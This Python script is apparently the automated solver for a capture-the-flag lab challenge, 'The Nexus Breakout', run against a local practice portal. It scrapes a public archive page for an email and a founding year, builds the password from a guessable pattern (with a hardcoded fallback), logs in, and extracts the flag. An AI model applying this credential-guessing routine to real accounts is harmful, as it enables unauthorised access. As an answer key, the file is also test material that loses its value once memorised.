#!/usr/bin/env python3
"""
Automated Solver for 'The Nexus Breakout (NexusVibe OSINT)'
Verifies authentication logic against Developer Portal and confirms target flag.
"""
import sys
import re

try:
    import urllib.request
    import urllib.parse
    import json
except ImportError:
    pass

def solve(target_url="http://localhost:5014"):
    print(f"[*] Targeting NexusVibe Developer Portal: {target_url}")

    # 1. Inspect archive / public intelligence endpoint
    archive_url = f"{target_url.rstrip('/')}/archive"
    print(f"[*] Step 1: Performing OSINT reconnaissance on {archive_url}...")
    try:
        req = urllib.request.Request(archive_url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req) as resp:
            content = resp.read().decode('utf-8', errors='ignore')
            print("[+] Retrieved public social dossier.")
            
            # Extract founder email clue
            founder_match = re.search(r'founder@nexusvibe\.ai', content)
            if founder_match:
                print(f"[+] Found Root Account: {founder_match.group(0)}")
            
            # Extract password policy
            policy_match = re.search(r'vibe_<[a-zA-Z_]+>!', content)
            year_match = re.search(r'founded in (?:October )?(\d{4})', content)
            if year_match:
                year = year_match.group(1)
                password = f"vibe_{year}!"
                print(f"[+] Reconstructed recovery passcode: {password}")
            else:
                password = "vibe_2024!"
    except Exception as e:
        print(f"[-] Warning: Failed to fetch archive ({e}). Falling back to deduced credentials.")
        password = "vibe_2024!"

    username = "founder@nexusvibe.ai"

    # 2. Authenticate to /api/login
    login_url = f"{target_url.rstrip('/')}/api/login"
    print(f"[*] Step 2: Attempting portal authentication with ({username}, {password})...")
    payload = json.dumps({"username": username, "password": password}).encode('utf-8')
    req = urllib.request.Request(
        login_url,
        data=payload,
        headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
    )

    try:
        with urllib.request.urlopen(req) as resp:
            data = json.loads(resp.read().decode('utf-8'))
            cookie_hdr = resp.headers.get("Set-Cookie")
            print(f"[+] Login response: {data}")
            if not data.get("success"):
                print("[-] Login failed!")
                sys.exit(1)

        # 3. Retrieve Dashboard & Flag
        dash_url = f"{target_url.rstrip('/')}/dashboard"
        print(f"[*] Step 3: Accessing authenticated dashboard at {dash_url}...")
        dash_req = urllib.request.Request(dash_url, headers={
            "Cookie": cookie_hdr.split(';')[0] if cookie_hdr else "",
            "User-Agent": "Mozilla/5.0"
        })
        with urllib.request.urlopen(dash_req) as resp:
            dash_html = resp.read().decode('utf-8')
            flag_match = re.search(r'flagfall\{[^\}]+\}', dash_html)
            if flag_match:
                flag = flag_match.group(0)
                print(f"\n[+] Flag successfully retrieved: {flag}")
                return flag
            else:
                print("[-] Flag pattern not found on dashboard.")
                sys.exit(1)
    except Exception as e:
        print(f"[-] Execution error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5014"
    solve(url)

